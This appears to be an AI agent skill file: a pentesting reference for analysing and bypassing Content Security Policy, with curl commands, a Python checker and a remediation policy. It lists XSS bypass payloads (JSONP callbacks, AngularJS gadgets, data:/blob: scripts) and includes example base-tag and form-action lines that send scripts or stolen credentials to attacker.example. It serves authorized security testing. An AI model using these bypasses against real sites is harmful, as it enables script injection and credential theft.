---
name: content-security-policy-reference
description: >
  CSP directives reference, common bypasses (JSONP endpoints, Angular ng-csp,
  base-uri, object-src), nonce/hash implementation, strict-dynamic,
  trusted types, report-only analysis. Use when analyzing and bypassing
  Content Security Policy in web applications.
---

# Content Security Policy Reference

## Purpose

Provide a comprehensive reference for analyzing and testing Content Security
Policy (CSP) implementations in web applications. This skill covers CSP
directive semantics, common misconfiguration patterns, practical bypass
techniques, and methods for evaluating CSP effectiveness during security
assessments.

## Prerequisites

- Browser developer tools (Chrome/Firefox)
- cURL for header analysis
- CSP Evaluator (https://csp-evaluator.withgoogle.com/) for automated analysis
- Burp Suite or Caido for response manipulation
- Understanding of XSS attack vectors
- Written authorization for testing the target application
- Knowledge of JavaScript and DOM APIs

## Core Workflow

### Phase 1 — CSP Header Discovery and Parsing

Extract and analyze the CSP configuration.

```bash
# Fetch CSP header
curl -sI https://target.example/ | grep -i "content-security-policy"

# Check for CSP in meta tag (alternative delivery)
curl -s https://target.example/ | grep -i "content-security-policy"
# <meta http-equiv="Content-Security-Policy" content="...">

# Check for Report-Only mode
curl -sI https://target.example/ | grep -i "content-security-policy-report-only"

# Parse CSP into individual directives
CSP=$(curl -sI https://target.example/ | grep -i "content-security-policy:" | \
  sed 's/content-security-policy://i' | tr -d '\r')
echo "$CSP" | tr ';' '\n' | sed 's/^ //'

# Analyze CSP with Google CSP Evaluator (automated)
# Visit: https://csp-evaluator.withgoogle.com/
# Or use the API

# Check CSP on all key pages (may differ per page)
for path in / /login /dashboard /api/docs /admin; do
  CSP=$(curl -sI "https://target.example$path" 2>/dev/null | \
    grep -i "content-security-policy:" | head -1)
  echo "$path: ${CSP:-NO CSP}"
done
```

Key CSP directives reference:

```
default-src    — Fallback for all fetch directives
script-src     — Controls JavaScript sources
style-src      — Controls CSS sources
img-src        — Controls image sources
connect-src    — Controls XHR/fetch/WebSocket destinations
font-src       — Controls font sources
object-src     — Controls <object>/<embed>/<applet>
media-src      — Controls audio/video sources
frame-src      — Controls <iframe> sources
child-src      — Controls workers and frames
worker-src     — Controls Web Worker sources
base-uri       — Controls <base> tag URLs
form-action    — Controls form submission targets
frame-ancestors — Controls who can embed this page (X-Frame-Options replacement)
report-uri     — Endpoint for CSP violation reports
report-to      — Modern reporting API endpoint
upgrade-insecure-requests — Upgrade HTTP to HTTPS
block-all-mixed-content   — Block all HTTP content on HTTPS pages
```

### Phase 2 — CSP Weakness Identification

Analyze each directive for exploitable weaknesses.

```bash
# Check for overly permissive directives
python3 -c "
csp = '''$(curl -sI https://target.example/ | grep -i 'content-security-policy:' | sed 's/content-security-policy://i' | tr -d '\r')'''

weaknesses = []

# Parse directives
directives = {}
for directive in csp.split(';'):
    directive = directive.strip()
    if not directive:
        continue
    parts = directive.split()
    if parts:
        directives[parts[0]] = parts[1:] if len(parts) > 1 else []

# Check for unsafe-inline
if \"'unsafe-inline'\" in directives.get('script-src', []):
    weaknesses.append('script-src allows unsafe-inline (XSS possible)')

# Check for unsafe-eval
if \"'unsafe-eval'\" in directives.get('script-src', []):
    weaknesses.append('script-src allows unsafe-eval (eval/Function/setTimeout string)')

# Check for wildcard
for name, values in directives.items():
    if '*' in values:
        weaknesses.append(f'{name} has wildcard (*)')

# Check for data: URI
if 'data:' in directives.get('script-src', []):
    weaknesses.append('script-src allows data: URI (XSS possible)')

# Check for missing directives
if 'script-src' not in directives and 'default-src' not in directives:
    weaknesses.append('No script-src or default-src (no script restrictions)')

if 'object-src' not in directives:
    weaknesses.append('Missing object-src (plugin-based XSS possible)')

if 'base-uri' not in directives:
    weaknesses.append('Missing base-uri (base tag injection possible)')

if 'form-action' not in directives:
    weaknesses.append('Missing form-action (form hijacking possible)')

for w in weaknesses:
    print(f'  [!] {w}')
if not weaknesses:
    print('  No obvious weaknesses found')
"
```

### Phase 3 — Script Source Bypass Techniques

Exploit common script-src misconfigurations.

```bash
# Bypass via JSONP endpoints on allowed domains
# If script-src includes a CDN that hosts JSONP endpoints
# Example: script-src https://accounts.google.com
# Exploit: <script src="https://accounts.google.com/o/oauth2/revoke?callback=alert(1)"></script>

# Common JSONP endpoint patterns on allowed domains
# *.google.com/complete/search?callback=PAYLOAD
# *.googleapis.com/customsearch/v1?callback=PAYLOAD
# cdnjs.cloudflare.com (hosts vulnerable libraries)

# Bypass via Angular/libraries on CDN
# If CSP allows CDN that hosts AngularJS:
# <script src="https://cdnjs.cloudflare.com/ajax/libs/angular.js/1.6.0/angular.min.js"></script>
# <div ng-app ng-csp><div ng-click="$event.view.alert(1)">click</div></div>

# Bypass via 'unsafe-inline' in script-src
# Direct inline script execution:
# <script>alert(1)</script>
# <img src=x onerror="alert(1)">
# <div onmouseover="alert(1)">hover me</div>

# Bypass via 'unsafe-eval'
# eval('alert(1)')
# new Function('alert(1)')()
# setTimeout('alert(1)', 0)
# setInterval('alert(1)', 0)

# Bypass via data: URI in script-src
# <script src="data:text/javascript,alert(1)"></script>

# Bypass via blob: URI
# If script-src includes blob:
# var b = new Blob(['alert(1)'], {type: 'text/javascript'});
# var url = URL.createObjectURL(b);
# var s = document.createElement('script'); s.src = url; document.body.append(s);

# Bypass via strict-dynamic with nonce (base tag injection)
# If CSP uses strict-dynamic but missing base-uri:
# <base href="https://attacker.example/">
# All relative script URLs now resolve to attacker's server

# Bypass via script nonce reuse
# Check if the same nonce appears on every page load
NONCE1=$(curl -s https://target.example/ | grep -oP "nonce=['\"]([^'\"]+)" | head -1)
NONCE2=$(curl -s https://target.example/ | grep -oP "nonce=['\"]([^'\"]+)" | head -1)
echo "Nonce 1: $NONCE1"
echo "Nonce 2: $NONCE2"
# If nonces are identical, they can be predicted
```

### Phase 4 — Object and Frame-Based Bypasses

Exploit non-script directives to achieve code execution.

```bash
# object-src bypass (Flash/plugin-based XSS)
# If object-src is not set, default-src applies
# If default-src allows a domain hosting SWF files:
# <object data="https://allowed-cdn.example/evil.swf"></object>

# frame-src / child-src bypass
# If frame-src allows data: or blob:
# <iframe src="data:text/html,<script>alert(1)</script>"></iframe>

# form-action bypass (credential theft)
# If form-action is not restricted:
# <form action="https://attacker.example/steal" method="POST">
#   <!-- inject hidden form that submits user data -->
# </form>

# base-uri bypass
# If base-uri is not restricted:
# <base href="https://attacker.example/">
# All relative URLs (including script src="script.js") resolve to attacker

# frame-ancestors bypass (clickjacking)
# CSP frame-ancestors overrides X-Frame-Options
# If frame-ancestors is missing, check X-Frame-Options
curl -sI https://target.example/ | grep -iE "frame-ancestors|x-frame-options"

# Test for policy injection via meta tag
# If an injection point exists before the CSP meta tag:
# <meta http-equiv="Content-Security-Policy" content="script-src 'unsafe-inline'">
# Some browsers may apply the first CSP encountered
```

### Phase 5 — Report-Only Analysis and Information Gathering

Leverage CSP reports for reconnaissance.

```bash
# Check for report-only mode
curl -sI https://target.example/ | grep -i "content-security-policy-report-only"

# Report-only CSP does NOT enforce restrictions
# It only sends violation reports to the report-uri/report-to endpoint
# XSS payloads will execute even if CSP-RO would block them

# Identify reporting endpoint
curl -sI https://target.example/ | grep -iE "report-uri|report-to"

# If report-uri is accessible, it may leak information about the application
# CSP violation reports contain:
# - document-uri: the page URL
# - violated-directive: which CSP rule was violated
# - blocked-uri: the resource that was blocked
# - source-file: the file that caused the violation
# - line-number: the line in the source

# Trigger controlled CSP violations to test reporting
# <script>
#   var img = new Image();
#   img.src = "https://csp-violation-trigger.example/test";
# </script>

# Check if CSP changes between HTTP and HTTPS
curl -sI http://target.example/ 2>/dev/null | grep -i "content-security-policy"
curl -sI https://target.example/ | grep -i "content-security-policy"
```

### Phase 6 — Nonce and Hash Based CSP Testing

Test nonce and hash implementations for weaknesses.

```bash
# Extract nonce values from page
curl -s https://target.example/ | grep -oP "nonce=['\"]([^'\"]+)['\"]" | sort -u

# Check nonce randomness (collect multiple samples)
for i in $(seq 1 10); do
  NONCE=$(curl -s https://target.example/ | grep -oP "nonce=['\"]([^'\"]+)['\"]" | head -1)
  echo "Request $i: $NONCE"
done
# All nonces should be different and unpredictable

# Check if nonce length is sufficient (>= 128 bits / 16 bytes)
NONCE=$(curl -s https://target.example/ | grep -oP "nonce='([^']+)'" | head -1 | cut -d"'" -f2)
echo "Nonce: $NONCE"
echo "Length: ${#NONCE} characters"

# Check for nonce in cacheable responses
curl -sI https://target.example/ | grep -iE "cache-control|etag|age"
# If the page with nonce is cached, the nonce becomes predictable

# Test strict-dynamic behavior
# With 'strict-dynamic', only scripts loaded by trusted (nonced) scripts execute
# Dynamically added scripts inherit trust
# Test: Can we inject a script that loads another script?

# Hash-based CSP verification
# Calculate hash of inline script
echo -n 'alert(1)' | openssl dgst -sha256 -binary | base64
# Compare with hash in CSP: 'sha256-BASE64HASH'

# Check if application uses both nonce and hash
curl -s https://target.example/ | grep -oP "('sha256-[^']+|'sha384-[^']+|'sha512-[^']+|nonce-[^'\"]+)"
```

### Phase 7 — CSP Bypass Reporting and Remediation

Document CSP findings with severity assessment.

```
For each CSP bypass found, document:

1. Current CSP Policy: exact header value
2. Weakness: specific directive misconfiguration
3. Bypass Technique: step-by-step exploitation
4. Proof of Concept: HTML/JS code that executes despite CSP
5. Impact: what an attacker can achieve (XSS, data theft, etc.)
6. Remediation: specific CSP directive changes needed

Severity Assessment:
  Critical: XSS payload executes due to CSP bypass
  High: Script execution possible via known gadgets on allowed domains
  Medium: Information disclosure via CSP violation reports
  Low: CSP is report-only (not enforced)
  Info: CSP could be strengthened (missing directives, broad sources)
```

```bash
# Generate remediation recommendations
python3 -c "
recommended_csp = [
    \"default-src 'none'\",
    \"script-src 'nonce-{random}' 'strict-dynamic'\",
    \"style-src 'self' 'unsafe-inline'\",   # unsafe-inline for styles is low risk
    \"img-src 'self' data:\",
    \"font-src 'self'\",
    \"connect-src 'self'\",
    \"frame-ancestors 'none'\",
    \"base-uri 'self'\",
    \"form-action 'self'\",
    \"object-src 'none'\",
    \"upgrade-insecure-requests\",
]
print('Recommended CSP:')
print('Content-Security-Policy: ' + '; '.join(recommended_csp))
"
```

## Quick Reference

| CSP Weakness              | Bypass Technique                      | Severity  |
|---------------------------|---------------------------------------|-----------|
| unsafe-inline             | Direct inline script/event handlers   | Critical  |
| unsafe-eval               | eval(), Function(), setTimeout(str)   | High      |
| data: in script-src       | `<script src="data:...">`             | Critical  |
| Wildcard (*)              | Host any script on any domain         | Critical  |
| JSONP on allowed domain   | callback=alert(1) via JSONP           | High      |
| AngularJS on CDN          | ng-csp template injection             | High      |
| Missing object-src        | Flash/plugin-based XSS                | Medium    |
| Missing base-uri          | `<base href>` hijack                  | Medium    |
| Missing form-action       | Form target hijacking                 | Medium    |
| Nonce reuse/predictable   | Predict nonce for injected script     | Critical  |
| Report-only mode          | No enforcement, XSS works             | High      |
| Cached nonce              | Reuse nonce from cached response      | High      |

## Constraints

- CSP bypass testing requires an existing XSS injection point to be useful
- JSONP-based bypasses depend on specific CDN endpoints being available
- AngularJS bypass requires the exact version to be hosted on the allowed CDN
- strict-dynamic significantly reduces bypass options — acknowledge its effectiveness
- CSP via meta tag cannot set frame-ancestors or report-uri/report-to
- Report-Only mode may indicate CSP is being rolled out; note this for the client
- Some CSP bypasses are browser-specific; test across Chrome, Firefox, and Safari
- Nonce-based CSP requires testing the nonce generation, not just the policy
- Do not dismiss CSP as useless because of one bypass; recommend incremental hardening
- Always provide a recommended CSP policy in the report, not just the bypass findings
